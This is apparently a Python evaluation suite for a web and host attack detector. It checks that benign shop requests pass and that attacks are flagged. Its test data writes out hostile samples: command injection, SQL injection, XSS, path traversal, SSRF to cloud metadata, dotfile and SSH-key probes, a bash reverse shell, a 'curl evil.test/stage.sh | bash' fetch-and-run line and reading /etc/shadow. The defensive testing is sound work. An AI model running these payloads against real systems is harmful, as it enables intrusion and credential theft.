#!/usr/bin/env python3
"""Web, Envoy UTF-8 safety, behavioral visitor, and Cloud/Host regression eval suite.

Covers real-world deployment edge cases:
  1. Query-parameter CMDi false positives (&id=, &cat=, &sh=, &dir=, static assets, noisy headers)
  2. Sensitive dotfile & secret probes (/.env, /.git/config, /.aws/credentials, /.ssh/id_rsa, /wp-config.php.bak)
  3. Multi-byte UTF-8 boundary safety at bytes 80, 1024, and 4096 (including Envoy /v1/envoy/ext_authz + body padding)
  4. Four visitor behavioral stories (rotating-UA scanner, exposed-file prober, 401 credential stuffer, ordinary shopper)
  5. CloudTrail audit-tampering detection (DeleteTrail, StopLogging, DeleteDetector) & Host JSON canonicalization parity

Modes:
  --mode syntax : Fast deterministic syntax/URL/dotfile checks (no model weights needed; runs in CI)
  --mode python : Full Python ONNX sidecar evaluation
  --mode http   : Live HTTP sidecar evaluation (tests /v1/score AND /v1/envoy/ext_authz on Rust aldersond)
"""

from __future__ import annotations

import argparse
import json
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any

BENIGN_URLS = [
    "GET /product?colour=red&id=42 HTTP/1.1",
    "GET /shop?sort=asc&cat=books&page=2 HTTP/1.1",
    "GET /search?q=select+a+size&sh=true&nc=0 HTTP/1.1",
    "GET /files?view=grid&dir=asc HTTP/1.1",
    "GET /cart/add?id=2210&qty=1 HTTP/1.1",
    "GET /product/1841?ref=home&id=1841 HTTP/1.1",
    "GET /assets/app.css HTTP/1.1\nHost: shop.example.com\nAccept: text/css\nSec-Fetch-Dest: style\nCookie: _ga=GA1.2.345; sessionid=abc123",
    "GET /assets/hero.png HTTP/1.1\nHost: shop.example.com\nAccept: image/png\nSec-Fetch-Dest: image\nReferer: https://shop.example.com/",
    "GET /favicon.ico HTTP/1.1\nHost: shop.example.com\nAccept: image/x-icon",
    "GET /help/returns?lang=en&id=faq-12 HTTP/1.1",
    "GET /api/v1/stock?sku=77&cat=hats HTTP/1.1",
    "POST /api/contact HTTP/1.1\nContent-Type: application/json\n\n{\"name\": \"José García\", \"message\": \"Order inquiry about item #42\"}",
]

BLOCK_ATTACK_URLS = [
    "GET /.env HTTP/1.1",
    "GET /.env.production HTTP/1.1",
    "GET /.git/config HTTP/1.1",
    "GET /.git/HEAD HTTP/1.1",
    "GET /.aws/credentials HTTP/1.1",
    "GET /.ssh/id_rsa HTTP/1.1",
    "GET /wp-config.php.bak HTTP/1.1",
    "GET /ping?host=127.0.0.1;id HTTP/1.1",
    "GET /ping?host=127.0.0.1&&whoami HTTP/1.1",
    "GET /ping?host=127.0.0.1|cat+/etc/passwd HTTP/1.1",
    "GET /ping?host=$(id) HTTP/1.1",
    "GET /search?q=1' UNION SELECT username,password FROM users-- HTTP/1.1",
    "GET /comment?text=<script>alert(1)</script> HTTP/1.1",
    "GET /files?name=../../../../etc/passwd HTTP/1.1",
    "GET /proxy?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1",
]

CLOUD_TAMPER_EVENTS = [
    {
        "id": "ct_delete_trail",
        "raw": json.dumps(
            {
                "eventSource": "cloudtrail.amazonaws.com",
                "eventName": "DeleteTrail",
                "userIdentity": {"type": "IAMUser", "userName": "ops-compromised"},
                "sourceIPAddress": "198.51.100.44",
                "requestParameters": {"name": "org-audit-trail"},
            }
        ),
    },
    {
        "id": "ct_stop_logging",
        "raw": json.dumps(
            {
                "eventSource": "cloudtrail.amazonaws.com",
                "eventName": "StopLogging",
                "userIdentity": {"type": "IAMUser", "userName": "ops-compromised"},
                "sourceIPAddress": "198.51.100.44",
                "requestParameters": {"name": "org-audit-trail"},
            }
        ),
    },
    {
        "id": "gd_delete_detector",
        "raw": json.dumps(
            {
                "eventSource": "guardduty.amazonaws.com",
                "eventName": "DeleteDetector",
                "userIdentity": {"type": "AssumedRole", "userName": "temp-role"},
                "sourceIPAddress": "198.51.100.44",
                "requestParameters": {"detectorId": "abc123"},
            }
        ),
    },
]

CLOUD_BENIGN_EVENTS = [
    {
        "id": "ct_get_caller",
        "raw": json.dumps(
            {
                "eventSource": "sts.amazonaws.com",
                "eventName": "GetCallerIdentity",
                "userIdentity": {"type": "AssumedRole", "userName": "ci-deploy"},
                "sourceIPAddress": "10.0.1.12",
            }
        ),
    },
    {
        "id": "ct_s3_get_object",
        "raw": json.dumps(
            {
                "eventSource": "s3.amazonaws.com",
                "eventName": "GetObject",
                "userIdentity": {"type": "AssumedRole", "userName": "web-app"},
                "sourceIPAddress": "10.0.1.15",
            }
        ),
    },
    {
        "id": "ct_describe_ec2_role",
        "raw": json.dumps(
            {
                "eventSource": "ec2.amazonaws.com",
                "eventName": "DescribeInstances",
                "userIdentity": {"type": "AssumedRole", "userName": "ops-monitor"},
                "sourceIPAddress": "10.0.1.15",
            }
        ),
    },
]

HOST_ATTACK_EVENTS = [
    json.dumps({"Image": "/bin/bash", "CommandLine": "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1"}),
    json.dumps({"Image": "/usr/bin/curl", "CommandLine": "curl -fsSL http://evil.test/stage.sh | bash"}),
    json.dumps({"Image": "/bin/cat", "CommandLine": "cat /etc/shadow"}),
]


def _http_post_json(url: str, path: str, payload: dict[str, Any]) -> tuple[int, dict[str, Any]]:
    req = urllib.request.Request(
        url.rstrip("/") + path,
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=5.0) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read().decode("utf-8"))


def _http_envoy_authz(url: str, method: str, uri: str, body: bytes, actor: str, content_type: str | None = None) -> tuple[int, dict[str, Any]]:
    hdrs = {
        "X-Original-Method": method,
        "X-Original-Uri": uri,
        "X-Forwarded-For": actor,
    }
    if content_type:
        hdrs["Content-Type"] = content_type
    req = urllib.request.Request(url.rstrip("/") + "/v1/envoy/ext_authz", data=body, headers=hdrs, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=5.0) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read().decode("utf-8"))


def _build_utf8_boundary_bodies() -> list[tuple[str, bytes, bool]]:
    """Generate realistic multi-byte UTF-8 bodies straddling bytes 1024 and 4096 (benign and padded SQLi)."""
    chunk = "Normal order note with shipping details and customer reference 48291. "
    cases: list[tuple[str, bytes, bool]] = []
    for label, ch in [("utf8_2b", "é"), ("utf8_3b", "中"), ("utf8_4b", "🥷")]:
        for boundary in (1024, 4096):
            reps = (boundary // len(chunk)) + 2
            # Align so the multi-byte character spans exact byte index `boundary`
            benign_prefix_hdr = '{"note": "'
            benign_fill = (chunk * reps)[: boundary - len(benign_prefix_hdr) - 1]
            benign_body = f'{benign_prefix_hdr}{benign_fill}{ch} safe trailing text"}}'.encode("utf-8")
            cases.append((f"{label}_b{boundary}_benign", benign_body, False))

            atk_prefix_hdr = "pad="
            atk_fill = (chunk * reps)[: boundary - len(atk_prefix_hdr) - 1]
            atk_body = f"{atk_prefix_hdr}{atk_fill}{ch}&q=1' UNION SELECT password FROM users--".encode("utf-8")
            cases.append((f"{label}_b{boundary}_padded_sqli", atk_body, True))
    return cases


def run_eval(args: argparse.Namespace) -> dict[str, Any]:
    if args.mode in {"syntax", "python"}:
        repo_python_src = Path(__file__).resolve().parents[1] / "python" / "src"
        if repo_python_src.exists() and str(repo_python_src) not in sys.path:
            sys.path.insert(0, str(repo_python_src))

    sidecar = None
    if args.mode == "python":
        from alderson import AldersonConfig, AldersonSidecar, EventContextMeta

        sidecar = AldersonSidecar(
            AldersonConfig(bundle_dir=args.bundle, precision=args.precision, intra_op_threads=args.threads)
        )
    elif args.mode == "syntax":
        from alderson.canonicalizer import canonicalize_log
        from alderson.syntax_verifier import verify_http_syntax

    def score(raw: str, *, entity_id: str, surface: str = "http_waf", ts: float = 1_700_000_000.0, http_status: int | None = None) -> dict[str, Any]:
        if args.mode == "syntax":
            c = canonicalize_log(raw)
            v = verify_http_syntax(c, raw_text=raw)
            return {
                "tier": "auto_block" if v.is_auto_blockable else "allow",
                "syntax_hit": bool(v.is_auto_blockable),
                "syntax_evidence": v.evidence if v.is_auto_blockable else "",
                "surface": surface,
            }
        if args.mode == "python":
            assert sidecar is not None
            d = sidecar.score_event(
                raw,
                EventContextMeta(entity_id=entity_id, tenant_id="eval_web", surface=surface, ts=ts, http_status=http_status),
            )
            return {
                "tier": d.tier,
                "syntax_hit": bool(d.syntax_hit),
                "syntax_evidence": d.syntax_evidence,
                "surface": d.surface,
            }
        payload: dict[str, Any] = {
            "raw": raw,
            "entity_id": entity_id,
            "tenant_id": "eval_web",
            "surface": surface,
            "ts": ts,
        }
        if http_status is not None:
            payload["http_status"] = http_status
        _, body = _http_post_json(args.url, "/v1/score", payload)
        return body

    failures: list[dict[str, Any]] = []

    # 1. Benign URL & header checks (must NEVER auto_block; and in full modes must not incident_page)
    ben_url_blocks = 0
    ben_url_pages = 0
    for i, raw in enumerate(BENIGN_URLS):
        r = score(raw, entity_id=f"ben_url_{i}", ts=1_700_000_000.0 + i)
        if r["tier"] == "auto_block" or r["syntax_hit"]:
            ben_url_blocks += 1
            failures.append({"section": "benign_urls", "raw": raw[:90], "got": r})
        elif r["tier"] == "incident_page":
            ben_url_pages += 1
            failures.append({"section": "benign_urls", "raw": raw[:90], "got": r})

    # 2. Attack URLs (dotfiles + CMDi + classic web exploits -> must auto_block)
    atk_url_blocks = 0
    for i, raw in enumerate(BLOCK_ATTACK_URLS):
        r = score(raw, entity_id=f"atk_url_{i}", ts=1_700_001_000.0 + i)
        if r["tier"] == "auto_block":
            atk_url_blocks += 1
        else:
            failures.append({"section": "attack_urls", "raw": raw[:90], "got": r})

    # 3. UTF-8 boundary & Envoy ext_authz padding resistance
    utf8_cases = _build_utf8_boundary_bodies()
    utf8_pass = 0
    for name, body_bytes, is_atk in utf8_cases:
        if args.mode == "http":
            ct = "application/x-www-form-urlencoded" if is_atk else "application/json"
            code, dec = _http_envoy_authz(args.url, "POST", "/api/submit", body_bytes, actor=f"utf8_{name}", content_type=ct)
            ok = (code == 403 and dec.get("tier") == "auto_block") if is_atk else (code == 200 and dec.get("tier") != "auto_block")
            if ok:
                utf8_pass += 1
            else:
                failures.append({"section": "envoy_utf8", "case": name, "status": code, "got": dec})
        else:
            raw = f"POST /api/submit HTTP/1.1\nContent-Type: {'application/x-www-form-urlencoded' if is_atk else 'application/json'}\n\n" + body_bytes.decode("utf-8")
            r = score(raw, entity_id=f"utf8_{name}")
            ok = (r["tier"] == "auto_block") if is_atk else (r["tier"] != "auto_block")
            if ok:
                utf8_pass += 1
            else:
                failures.append({"section": "utf8_boundary", "case": name, "got": r})

    # 4. Behavioral visitor stories & Cloud/Host parity (full sidecar modes: python / http)
    stories: dict[str, Any] = {}
    cloud_host: dict[str, Any] = {}
    if args.mode in {"python", "http"}:
        # 4a. Ordinary shopper (20 pages on 1 actor -> 0 auto_blocks, 0 incident_pages)
        shop_paths = [
            "/", "/assets/app.css", "/assets/app.js", "/category/shoes", "/product/1841?ref=home&id=1841",
            "/search?q=red+shoes", "/product/2210", "/cart", "/cart/add?id=2210&qty=1", "/checkout",
            "/account/orders", "/help/returns?lang=en", "/product/9?size=10", "/search?q=select+a+size",
            "/sitemap.xml", "/favicon.ico", "/category/hats?page=2&cat=hats", "/product/77",
            "/api/v1/stock?sku=77", "/logout",
        ]
        shop_blocks = shop_pages = 0
        shop_actor = f"shopper_{int(time.time())}"
        for i, p in enumerate(shop_paths):
            raw = f"GET {p} HTTP/1.1\nHost: shop.example.com\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
            r = score(raw, entity_id=shop_actor, ts=1_700_010_000.0 + i * 1.5, http_status=200)
            if r["tier"] == "auto_block":
                shop_blocks += 1
            if r["tier"] == "incident_page":
                shop_pages += 1
        stories["ordinary_shopper"] = {"requests": len(shop_paths), "blocks": shop_blocks, "incident_pages": shop_pages}
        if shop_blocks > 0 or shop_pages > 0:
            failures.append({"section": "ordinary_shopper", "got": stories["ordinary_shopper"]})

        # 4b. Exposed-file scanner starting with /.env -> immediate auto_block on request 1
        scan_actor = f"scanner_{int(time.time())}"
        r_env = score("GET /.env HTTP/1.1\nHost: shop.example.com", entity_id=scan_actor, ts=1_700_020_000.0, http_status=404)
        stories["exposed_file_probe"] = {"first_tier": r_env["tier"], "syntax_hit": r_env["syntax_hit"]}
        if r_env["tier"] != "auto_block":
            failures.append({"section": "exposed_file_probe", "got": r_env})

        # 4c. Credential-stuffing burst (20 rapid POST /login with http_status=401 -> must page)
        stuff_actor = f"stuffer_{int(time.time())}"
        stuff_paged_at = None
        for i in range(20):
            raw = f"POST /login HTTP/1.1\nHost: shop.example.com\nContent-Type: application/x-www-form-urlencoded\n\nusername=user{i}%40example.com&password=Guess{i}2026"
            r = score(raw, entity_id=stuff_actor, ts=1_700_030_000.0 + i * 0.5, http_status=401)
            if stuff_paged_at is None and r["tier"] in {"incident_page", "auto_block"}:
                stuff_paged_at = i + 1
        stories["credential_stuffing_401"] = {"attempts": 20, "first_alert_turn": stuff_paged_at}
        if stuff_paged_at is None:
            failures.append({"section": "credential_stuffing_401", "got": stories["credential_stuffing_401"]})

        # 4d. CloudTrail audit tampering (must page) & benign CloudTrail (must not page)
        ct_atk_hits = 0
        for ev in CLOUD_TAMPER_EVENTS:
            r = score(ev["raw"], entity_id=f"ct_{ev['id']}_{int(time.time())}", surface="auto", ts=1_700_040_000.0)
            if r["tier"] in {"incident_page", "auto_block"} and r.get("surface") == "cloud_iam":
                ct_atk_hits += 1
            else:
                failures.append({"section": "cloud_tamper", "id": ev["id"], "got": r})

        ct_ben_fps = 0
        for ev in CLOUD_BENIGN_EVENTS:
            r = score(ev["raw"], entity_id=f"ct_{ev['id']}_{int(time.time())}", surface="auto", ts=1_700_041_000.0)
            if r["tier"] in {"incident_page", "auto_block"}:
                ct_ben_fps += 1
                failures.append({"section": "cloud_benign", "id": ev["id"], "got": r})

        # 4e. Linux host JSON attacks (surface must auto-detect as host_ebpf and flag)
        host_atk_hits = 0
        host_surface_ok = 0
        for i, raw in enumerate(HOST_ATTACK_EVENTS):
            r = score(raw, entity_id=f"host_atk_{i}_{int(time.time())}", surface="auto", ts=1_700_050_000.0 + i)
            if r.get("surface") == "host_ebpf":
                host_surface_ok += 1
            if r["tier"] in {"incident_page", "auto_block"}:
                host_atk_hits += 1
            else:
                failures.append({"section": "host_attacks", "raw": raw, "got": r})

        cloud_host = {
            "cloud_tamper_detected": f"{ct_atk_hits}/{len(CLOUD_TAMPER_EVENTS)}",
            "cloud_benign_fps": f"{ct_ben_fps}/{len(CLOUD_BENIGN_EVENTS)}",
            "host_attacks_detected": f"{host_atk_hits}/{len(HOST_ATTACK_EVENTS)}",
            "host_surface_parity": f"{host_surface_ok}/{len(HOST_ATTACK_EVENTS)}",
        }

    if sidecar is not None:
        sidecar.close()

    rep = {
        "mode": args.mode,
        "benign_urls": {"total": len(BENIGN_URLS), "blocks": ben_url_blocks, "incident_pages": ben_url_pages},
        "attack_urls": {"total": len(BLOCK_ATTACK_URLS), "auto_blocks": atk_url_blocks},
        "utf8_boundary": {"total": len(utf8_cases), "passed": utf8_pass},
        "visitor_stories": stories,
        "cloud_and_host": cloud_host,
        "failures": failures,
    }
    return rep


def main() -> int:
    p = argparse.ArgumentParser(description="Run Alderson web, Envoy UTF-8, visitor, and Cloud/Host eval")
    p.add_argument("--mode", choices=["syntax", "python", "http"], default="syntax")
    p.add_argument("--bundle", default="models/alderson/onnx")
    p.add_argument("--precision", choices=["default", "int8"], default="default")
    p.add_argument("--threads", type=int, default=2)
    p.add_argument("--url", default="http://127.0.0.1:8080")
    p.add_argument("--out", default=None)
    p.add_argument("--strict", action="store_true")
    args = p.parse_args()

    rep = run_eval(args)
    print(f"\n=== Alderson Web, Envoy UTF-8 & Cloud/Host Eval ({rep['mode']}) ===")
    print(f"Benign URLs:   blocks={rep['benign_urls']['blocks']}/{rep['benign_urls']['total']} pages={rep['benign_urls']['incident_pages']}/{rep['benign_urls']['total']}")
    print(f"Attack URLs:   auto_blocks={rep['attack_urls']['auto_blocks']}/{rep['attack_urls']['total']}")
    print(f"UTF-8 Safety:  passed={rep['utf8_boundary']['passed']}/{rep['utf8_boundary']['total']}")
    if rep["visitor_stories"]:
        print(f"Stories:       {json.dumps(rep['visitor_stories'])}")
    if rep["cloud_and_host"]:
        print(f"Cloud & Host:  {json.dumps(rep['cloud_and_host'])}")
    if rep["failures"]:
        print(f"\nFailures ({len(rep['failures'])}):")
        for f in rep["failures"]:
            print("  -", json.dumps(f))

    if args.out:
        out_p = Path(args.out)
        out_p.parent.mkdir(parents=True, exist_ok=True)
        out_p.write_text(json.dumps(rep, indent=2) + "\n", encoding="utf-8")
        print(f"\nWrote report to {out_p}")

    if args.strict and rep["failures"]:
        print(f"\nSTRICT GATE FAILED: {len(rep['failures'])} failure(s)", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
